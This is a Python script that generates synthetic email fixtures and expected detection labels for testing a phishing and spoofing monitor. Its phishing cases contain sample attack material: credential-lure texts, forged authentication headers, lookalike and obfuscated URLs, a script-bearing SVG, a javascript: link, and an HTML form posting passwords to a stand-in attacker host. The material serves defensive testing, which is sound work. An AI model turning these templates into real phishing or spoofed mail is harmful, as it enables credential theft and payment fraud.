#!/usr/bin/env python3
"""Generate synthetic .eml fixtures for MAIL GUARD monitor tests.

All domains are reserved (example.com/net/org, *.test, *.invalid) and all
IPs are RFC 5737 documentation addresses or RFC 1918, except where a test
needs a specific class. No real mail, no real people.

Usage: gen_fixtures.py OUTDIR   (writes *.eml + expected.json)
"""

import base64
import json
import os
import sys

MX = "mx.cloudflare.net"
DATE = "Thu, 03 Dec 2026 10:00:00 +0900"
RCV_TS = "Thu, 03 Dec 2026 01:00:05 +0000"


def rcv_mx(helo, ip, ts=RCV_TS):
    return ("Received: from %s (%s [%s])\r\n\tby %s with ESMTPS id 4abc;\r\n\t%s"
            % (helo, helo, ip, MX, ts))


def rcv_ext(helo, ip, by, ts="Thu, 03 Dec 2026 01:00:02 +0000"):
    return ("Received: from %s (%s [%s])\r\n\tby %s with ESMTP id 9xyz;\r\n\t%s"
            % (helo, helo, ip, by, ts))


def ar(spf="pass", dkim="pass", dmarc="pass", mf="example.com",
       hd="example.com", hf="example.com", authserv=MX):
    return ("Authentication-Results: %s;\r\n\tdkim=%s header.d=%s header.s=s1;\r\n"
            "\tspf=%s (domain of designates sender) smtp.mailfrom=bounce@%s;\r\n"
            "\tdmarc=%s header.from=%s"
            % (authserv, dkim, hd, spf, mf, dmarc, hf))


def dkimsig(d, a="rsa-sha256"):
    return ("DKIM-Signature: v=1; a=%s; c=relaxed/relaxed; d=%s; s=s1;\r\n"
            "\th=from:to:subject:date; bh=AAAA; b=BBBB" % (a, d))


def msg(headers, body_headers, body):
    h = [x for x in headers if x]
    return ("\r\n".join(h + body_headers) + "\r\n\r\n" + body).encode("utf-8") \
        if isinstance(body, str) else \
        ("\r\n".join(h + body_headers) + "\r\n\r\n").encode("utf-8") + body


def std(frm, subj="Notice", to="user@example.org", rp=None, extra=None,
        mid="<1@example.com>"):
    out = ["Return-Path: <%s>" % (rp or "bounce@example.com"),
           "From: %s" % frm, "To: %s" % to, "Subject: %s" % subj,
           "Date: %s" % DATE, "Message-ID: %s" % mid, "MIME-Version: 1.0"]
    return out + (extra or [])


TXT = ["Content-Type: text/plain; charset=utf-8",
       "Content-Transfer-Encoding: 8bit"]
HTMLH = ["Content-Type: text/html; charset=utf-8",
         "Content-Transfer-Encoding: 8bit"]


def mixed(text, attachments, html_body=None):
    b = "BOUNDARY42"
    parts = ["--%s\r\nContent-Type: text/plain; charset=utf-8\r\n\r\n%s\r\n" % (b, text)]
    if html_body:
        parts.append("--%s\r\nContent-Type: text/html; charset=utf-8\r\n\r\n%s\r\n" % (b, html_body))
    for name, ctype, data in attachments:
        enc = base64.b64encode(data).decode()
        parts.append("--%s\r\nContent-Type: %s; name=\"%s\"\r\n"
                     "Content-Disposition: attachment; filename=\"%s\"\r\n"
                     "Content-Transfer-Encoding: base64\r\n\r\n%s\r\n"
                     % (b, ctype, name, name, enc))
    return (["Content-Type: multipart/mixed; boundary=\"%s\"" % b],
            "".join(parts) + "--%s--\r\n" % b)


CASES = {}
EXPECT = {}


def case(name, label, data, must=(), must_not=(), note=""):
    CASES[name] = data
    EXPECT[name] = {"label": label, "must_include": list(must),
                    "must_not_include": list(must_not), "note": note}


GOOD_RCV = rcv_mx("mail.example.com", "192.0.2.10")

# ------------------------------------------------------------ legitimate
case("L01_aligned_plain.eml", "legit", msg(
    [ar(), GOOD_RCV, dkimsig("example.com")] + std("Example Support <support@example.com>", "Your receipt"),
    TXT, "Thank you. Details: https://www.example.com/orders/123\r\n"),
    must_not=["forged_auth_results", "url_anchor_mismatch", "dmarc_fail"])

case("L02_esp_newsletter.eml", "legit", msg(
    [ar(mf="esp.example.net", hd="shop.example.com", hf="shop.example.com"),
     rcv_mx("out.esp.example.net", "192.0.2.20"), dkimsig("shop.example.com"),
     dkimsig("esp.example.net")] +
    std("Shop <news@shop.example.com>", "December sale", rp="b-123@esp.example.net"),
    HTMLH, '<p>Sale!</p><a href="https://click.esp.example.net/t/abc">View in browser</a>'
           ' <a href="https://click.esp.example.net/t/def">Unsubscribe</a>\r\n'),
    must=["return_path_misaligned"], must_not=["url_anchor_mismatch"],
    note="ESP: envelope misaligned but DKIM aligned -> low only")

case("L03_iso2022jp.eml", "legit", (
    "\r\n".join([ar(), GOOD_RCV, dkimsig("example.com")] +
                std("=?ISO-2022-JP?B?GyRCJDQwRkZiGyhC?= <info@example.com>",
                    "=?ISO-2022-JP?B?GyRCJCpMZCQkOWckbyQ7GyhC?=") +
                ["Content-Type: text/plain; charset=ISO-2022-JP",
                 "Content-Transfer-Encoding: 7bit"]).encode("ascii") +
    b"\r\n\r\n" + "お問い合わせありがとうございます。\r\nhttps://www.example.com/faq\r\n".encode("iso-2022-jp")),
    must_not=["mime_defects", "url_anchor_mismatch"])

case("L04_password_reset_ja.eml", "legit", msg(
    [ar(), GOOD_RCV, dkimsig("example.com")] + std("Example <no-reply@example.com>", "パスワード再設定"),
    TXT, "パスワードを確認してください。再設定: https://accounts.example.com/reset?t=abc\r\n"),
    must=["credential_lure_wording"], must_not=["credential_lure_with_risk"],
    note="legit security notice; lure wording must stay info")

case("L05_2fa_en.eml", "legit", msg(
    [ar(), GOOD_RCV, dkimsig("example.com")] + std("Example <security@example.com>", "New sign-in"),
    TXT, "We noticed an unusual sign-in. If this was you, ignore. Review: https://example.com/security\r\n"),
    must_not=["credential_lure_with_risk"])

_html6 = ('<html><body><p>Hello</p><a href="https://www.example.com/a">https://www.example.com/a</a>'
          '<img src="https://img.example.com/x.png"></body></html>')
case("L06_alt_base64_html.eml", "legit", msg(
    [ar(), GOOD_RCV, dkimsig("example.com")] + std("Example <hello@example.com>"),
    ['Content-Type: multipart/alternative; boundary="ALT"'],
    "--ALT\r\nContent-Type: text/plain; charset=utf-8\r\n\r\nHello https://www.example.com/a\r\n"
    "--ALT\r\nContent-Type: text/html; charset=utf-8\r\nContent-Transfer-Encoding: base64\r\n\r\n"
    + base64.encodebytes(_html6.encode()).decode().replace("\n", "\r\n") + "--ALT--\r\n"),
    must_not=["url_anchor_mismatch", "mime_defects"])

_h, _b = mixed("Invoice attached.", [("invoice-2026-12.pdf", "application/pdf", b"%PDF-1.4\n%fake\n")])
case("L07_pdf_attachment.eml", "legit", msg(
    [ar(), GOOD_RCV, dkimsig("example.com")] + std("Billing <billing@example.com>", "Invoice"), _h, _b),
    must_not=["attachment_dangerous", "attachment_double_extension"])

case("L08_mailing_list.eml", "legit", msg(
    [ar(spf="pass", dkim="pass", dmarc="fail", mf="lists.example.org", hd="lists.example.org",
        hf="example.net"),
     rcv_mx("lists.example.org", "192.0.2.30"), dkimsig("lists.example.org")] +
    std("Alice <alice@example.net>", "[dev] weekly notes", rp="dev-bounces@lists.example.org",
        extra=["List-Id: <dev.lists.example.org>"]),
    TXT, "Notes at https://wiki.example.org/dev\r\n"),
    note="KNOWN HARD: list rewrites break DMARC; header-only tools flag it")

case("L09_cp932.eml", "legit",
     "\r\n".join([ar(), GOOD_RCV, dkimsig("example.com")] + std("Example <info@example.com>", "Order") +
                 ["Content-Type: text/plain; charset=Shift_JIS",
                  "Content-Transfer-Encoding: 8bit"]).encode("ascii") +
     b"\r\n\r\n" + "ご注文を承りました。①配送状況: https://www.example.com/track\r\n".encode("cp932"),
     must_not=["mime_defects"])

case("L10_subdomain_sender.eml", "legit", msg(
    [ar(mf="mail.example.com", hd="mail.example.com", hf="example.com"),
     rcv_mx("smtp.mail.example.com", "192.0.2.11"), dkimsig("mail.example.com")] +
    std("Example <notice@example.com>", rp="b@mail.example.com"),
    HTMLH, '<a href="https://www.example.com/x">www.example.com</a>\r\n'),
    must_not=["return_path_misaligned", "url_anchor_mismatch", "dkim_d_misaligned"])

# ----------------------------------------------------- phishing / spoof
case("P01_display_name_spoof.eml", "phish", msg(
    [ar(spf="pass", dkim="none", dmarc="none", mf="evil.test", hd="", hf="evil.test"),
     rcv_mx("mx.evil.test", "198.51.100.5")] +
    std('"support@paypal.com" <x@evil.test>', "Account limited", rp="x@evil.test"),
    TXT, "Your account suspended. Log in: https://paypal-login.test/verify\r\n"),
    must=["display_name_spoof", "url_brand_impersonation", "credential_lure_with_risk"])

case("P02_forged_ar_below_boundary.eml", "spoof", msg(
    [ar(spf="fail", dkim="none", dmarc="fail", mf="mailer.test", hd="", hf="bank.example"),
     rcv_mx("relay.mailer.test", "198.51.100.9"),
     rcv_ext("localhost", "10.1.1.1", "relay.mailer.test"),
     ar(hf="bank.example", hd="bank.example", mf="bank.example")] +
    std("Bank <alerts@bank.example>", "Security alert", rp="x@mailer.test"),
    TXT, "Please confirm: https://bank.example.mailer.test/login\r\n"),
    must=["forged_auth_results", "dmarc_fail"])

case("P02b_forged_ar_direct_connect.eml", "spoof", msg(
    [rcv_mx("attacker.test", "198.51.100.66"),
     ar(hf="bank.example", hd="bank.example", mf="bank.example")] +
    std("Bank <alerts@bank.example>", "Security alert", rp="alerts@bank.example"),
    TXT, "Please confirm your password at https://198.51.100.66/bank\r\n"),
    must=["forged_auth_results", "no_trusted_auth_results", "url_ip_literal"])

case("P03_untrusted_authserv.eml", "phish", msg(
    [rcv_mx("mx.evil.test", "198.51.100.7"),
     ar(authserv="mx.evil.test")] +
    std("Admin <admin@evil.test>", "Mailbox full", rp="admin@evil.test"),
    TXT, "Your mailbox is full. Verify your account: http://198.51.100.7/owa\r\n"),
    must=["untrusted_auth_results_ignored", "no_trusted_auth_results", "url_ip_literal"],
    must_not=["forged_auth_results"])

case("P04_anchor_mismatch.eml", "phish", msg(
    [ar(spf="pass", dkim="pass", dmarc="pass", mf="mybank-notice.test", hd="mybank-notice.test",
        hf="mybank-notice.test"), rcv_mx("o1.mybank-notice.test", "198.51.100.8"),
     dkimsig("mybank-notice.test")] +
    std("MyBank <info@mybank-notice.test>", rp="b@mybank-notice.test"),
    HTMLH, '<p>アカウントが停止されました。</p><a href="http://mybank-verify.test/login">'
           'https://www.mybank.example/login</a>\r\n'),
    must=["url_anchor_mismatch", "credential_lure_with_risk"],
    note="attacker domain with full auth pass; detected only via link")

case("P05_userinfo_ip.eml", "phish", msg(
    [ar(dmarc="none", spf="pass", dkim="none", mf="evil.test", hf="evil.test", hd=""),
     rcv_mx("mx.evil.test", "198.51.100.5")] + std("Amazon <shop@evil.test>", rp="a@evil.test"),
    TXT, "Update your payment: https://www.amazon.co.jp@198.51.100.7/signin\r\n"),
    must=["url_userinfo", "url_ip_literal", "display_name_brand"])

case("P06_backslash_url.eml", "phish", msg(
    [ar(dmarc="fail", spf="fail", dkim="none", mf="evil.test", hf="example.com", hd=""),
     rcv_mx("mx.evil.test", "198.51.100.5")] + std("Example <support@example.com>", rp="z@evil.test"),
    HTMLH, '<a href="https:\\\\microsoft-login.test\\auth">Sign in</a>\r\n'),
    must=["url_obfuscated_slashes", "url_brand_impersonation", "dmarc_fail", "spf_fail"])

case("P07_punycode.eml", "phish", msg(
    [ar(dmarc="none", mf="xn--pypal-4ve.test", hd="", dkim="none", hf="xn--pypal-4ve.test"),
     rcv_mx("mx.xn--pypal-4ve.test", "198.51.100.12")] +
    std("Support <s@xn--pypal-4ve.test>", rp="s@xn--pypal-4ve.test"),
    TXT, "Confirm your password: https://xn--pypal-4ve.test/login\r\n"),
    must=["url_punycode", "credential_lure_with_risk"])

case("P08_shortener.eml", "phish", msg(
    [ar(dmarc="fail", spf="softfail", dkim="none", mf="evil.test", hf="example.com", hd=""),
     rcv_mx("mx.evil.test", "198.51.100.5")] + std("Example IT <it@example.com>", rp="q@evil.test"),
    TXT, "Account suspended. Restore: https://bit.ly/3abcDEF\r\n"),
    must=["url_shortener", "dmarc_fail", "spf_softfail"])

_h, _b = mixed("See invoice.", [("invoice.pdf.exe", "application/octet-stream", b"MZ\x90\x00fake")])
case("P09_double_ext.eml", "phish", msg(
    [ar(), GOOD_RCV, dkimsig("example.com")] + std("Billing <billing@example.com>", "Invoice"), _h, _b),
    must=["attachment_double_extension", "attachment_dangerous"],
    note="sender authentication passes (compromised account scenario)")

_h, _b = mixed("Scan attached.", [("scan‮fdp.exe", "application/octet-stream", b"MZfake")])
case("P10_rtlo.eml", "phish", msg(
    [ar(), GOOD_RCV, dkimsig("example.com")] + std("Copier <scan@example.com>", "Scan"), _h, _b),
    must=["attachment_rtlo"])

_h, _b = mixed("Voicemail.", [("voicemail.html", "text/html",
                               b'<form action="https://collect.evil.test/p"><input name=pw></form>')])
case("P11_html_attachment.eml", "phish", msg(
    [ar(dmarc="none", spf="pass", dkim="none", mf="evil.test", hf="evil.test", hd=""),
     rcv_mx("mx.evil.test", "198.51.100.5")] + std("Voicemail <vm@evil.test>", rp="vm@evil.test"), _h, _b),
    must=["attachment_dangerous"])

case("P12_bec_reply_to.eml", "phish", msg(
    [ar(dmarc="none", spf="pass", dkim="none", mf="examp1e.test", hf="examp1e.test", hd=""),
     rcv_mx("mx.examp1e.test", "198.51.100.13")] +
    std("CEO Taro <ceo@examp1e.test>", "至急: 振込依頼", rp="ceo@examp1e.test",
        extra=["Reply-To: ceo.private@freemail.test"]),
    TXT, "本日中に下記口座へ振込をお願いします。詳細は返信で。\r\n"),
    must=["reply_to_divergent", "bec_payment_request", "lookalike_domain"],
    note="BEC: no link; caught via Reply-To + payment wording + lookalike")

case("P13_boundary_private_ip.eml", "spoof", msg(
    [ar(dmarc="fail", spf="fail", dkim="none", mf="example.com", hf="example.com", hd=""),
     rcv_mx("mail.example.com", "10.0.0.5")] + std("Example <ceo@example.com>"),
    TXT, "Please process the attached payment.\r\n"),
    must=["boundary_ip_not_public", "dmarc_fail"])

case("P14_time_reversal.eml", "spoof", msg(
    [ar(dmarc="fail", spf="none", dkim="none", mf="evil.test", hf="example.com", hd=""),
     rcv_mx("mx.evil.test", "198.51.100.5", "Thu, 03 Dec 2026 01:00:05 +0000"),
     rcv_ext("a.evil.test", "198.51.100.6", "mx.evil.test", "Fri, 04 Dec 2026 09:00:00 +0000")] +
    ["Return-Path: <z@evil.test>", "From: Example <a@example.com>", "To: user@example.org",
     "Subject: Hi", "Date: Sun, 06 Dec 2026 10:00:00 +0000", "Message-ID: <x@evil.test>"],
    TXT, "hello\r\n"),
    must=["received_time_reversal", "date_in_future", "dmarc_fail"])

case("P15_multiple_from.eml", "spoof", msg(
    [ar(dmarc="pass", hf="evil.test", mf="evil.test", hd="evil.test"),
     rcv_mx("mx.evil.test", "198.51.100.5"), dkimsig("evil.test"),
     "From: Example <ceo@example.com>"] +
    std("Attacker <a@evil.test>", rp="a@evil.test"),
    TXT, "Approve the transfer.\r\n"),
    must=["from_header_count"])

case("P16_javascript_href.eml", "phish", msg(
    [ar(dmarc="none", spf="pass", dkim="none", mf="evil.test", hf="evil.test", hd=""),
     rcv_mx("mx.evil.test", "198.51.100.5")] + std("Notice <n@evil.test>", rp="n@evil.test"),
    HTMLH, '<a href="javascript:location=\'https://evil.test/\'">Open</a>\r\n'),
    must=["url_script_scheme"])

case("P17_data_href.eml", "phish", msg(
    [ar(dmarc="none", spf="pass", dkim="none", mf="evil.test", hf="evil.test", hd=""),
     rcv_mx("mx.evil.test", "198.51.100.5")] + std("Notice <n@evil.test>", rp="n@evil.test"),
    HTMLH, '<a href="data:text/html;base64,PGZvcm0+">Open document</a>\r\n'),
    must=["url_script_scheme"])

case("P18_decimal_ip.eml", "phish", msg(
    [ar(dmarc="none", spf="pass", dkim="none", mf="evil.test", hf="evil.test", hd=""),
     rcv_mx("mx.evil.test", "198.51.100.5")] + std("Notice <n@evil.test>", rp="n@evil.test"),
    TXT, "Verify your account: http://3325256711/login\r\n"),
    must=["url_ip_literal", "credential_lure_with_risk"])

case("P19_envelope_spoof.eml", "spoof", msg(
    [ar(dmarc="fail", spf="fail", dkim="fail", mf="mailer.test", hd="mailer.test", hf="example.com"),
     rcv_mx("smtp.mailer.test", "198.51.100.40"), dkimsig("mailer.test")] +
    std("Example HR <hr@example.com>", "Salary update", rp="bounce@mailer.test"),
    TXT, "Open your salary statement: https://hr-portal.mailer.test/s\r\n"),
    must=["dmarc_fail", "spf_fail", "dkim_fail", "return_path_misaligned", "dkim_d_misaligned"])

case("P20_rakuten_ja.eml", "phish", msg(
    [ar(spf="pass", dkim="pass", dmarc="pass", mf="rakuten-card-security.test",
        hd="rakuten-card-security.test", hf="rakuten-card-security.test"),
     rcv_mx("mx.rakuten-card-security.test", "198.51.100.50"),
     dkimsig("rakuten-card-security.test")] +
    std("=?UTF-8?B?5qW95aSp44Kr44O844OJ?= <info@rakuten-card-security.test>",
        "=?UTF-8?B?44CQ6YeN6KaB44CR44GU5pys5Lq656K66KqN?=", rp="b@rakuten-card-security.test"),
    TXT, "不正なアクセスを検知しました。本人確認: https://rakuten-card-security.test/auth\r\n"),
    must=["url_brand_impersonation", "credential_lure_with_risk"])

case("P21_lookalike_full_auth.eml", "phish", msg(
    [ar(mf="examp1e.com", hd="examp1e.com", hf="examp1e.com"),
     rcv_mx("mx.examp1e.com", "198.51.100.60"), dkimsig("examp1e.com")] +
    std("Example Support <support@examp1e.com>", "Action required", rp="b@examp1e.com"),
    TXT, "Please verify your account at https://www.examp1e.com/verify\r\n"),
    must=["lookalike_domain"],
    note="lookalike with full SPF/DKIM/DMARC pass; needs protected_domains")

_h, _b = mixed("Fax.", [("fax.svg", "image/svg+xml", b'<svg><script>location="https://evil.test"</script></svg>')])
case("P22_svg_attachment.eml", "phish", msg(
    [ar(dmarc="none", spf="pass", dkim="none", mf="evil.test", hf="evil.test", hd=""),
     rcv_mx("mx.evil.test", "198.51.100.5")] + std("Fax <fax@evil.test>", rp="fax@evil.test"), _h, _b),
    must=["attachment_dangerous"])

case("P23_ar_header_from_mismatch.eml", "spoof", msg(
    [ar(dmarc="pass", mf="evil.test", hd="evil.test", hf="evil.test"),
     rcv_mx("mx.evil.test", "198.51.100.5"), dkimsig("evil.test")] +
    std("Bank <alerts@bank.example>", rp="x@evil.test"),
    TXT, "Hello\r\n"),
    must=["dmarc_header_from_mismatch"])

# -------------------------------------------------------- robustness
case("E01_not_email.eml", "error", b"\x00\x01\x02 this is not a mail file at all \xff\xfe",
     must=["not_an_email"], must_not=["from_header_count"])
case("E02_empty.eml", "error", b"", must=["empty_message"])
case("E03_truncated_mime.eml", "error", msg(
    [ar(), GOOD_RCV] + std("Example <a@example.com>"),
    ['Content-Type: multipart/mixed; boundary="NOEND"'],
    "--NOEND\r\nContent-Type: text/plain\r\n\r\ntruncated https://www.example.com/"),
    must=["mime_defects"])
case("E04_raw_8bit_header.eml", "error",
     b"Received: from a.example.com (a.example.com [192.0.2.10])\r\n\tby mx.cloudflare.net; " +
     RCV_TS.encode() + b"\r\nFrom: \xe5\xb1\xb1\xe7\x94\xb0 \xad <a@example.com>\r\n"
     b"Subject: \x93\xfa\x96\x7b\r\nDate: " + DATE.encode() + b"\r\nMessage-ID: <e4@example.com>\r\n\r\nbody\r\n",
     must=["no_trusted_auth_results"])


def main(out):
    os.makedirs(out, exist_ok=True)
    for name, data in CASES.items():
        with open(os.path.join(out, name), "wb") as fh:
            fh.write(data)
    with open(os.path.join(out, "expected.json"), "w", encoding="utf-8") as fh:
        json.dump(EXPECT, fh, ensure_ascii=False, indent=1, sort_keys=True)
    print("wrote %d fixtures to %s" % (len(CASES), out))


if __name__ == "__main__":
    main(sys.argv[1] if len(sys.argv) > 1 else "fixtures")
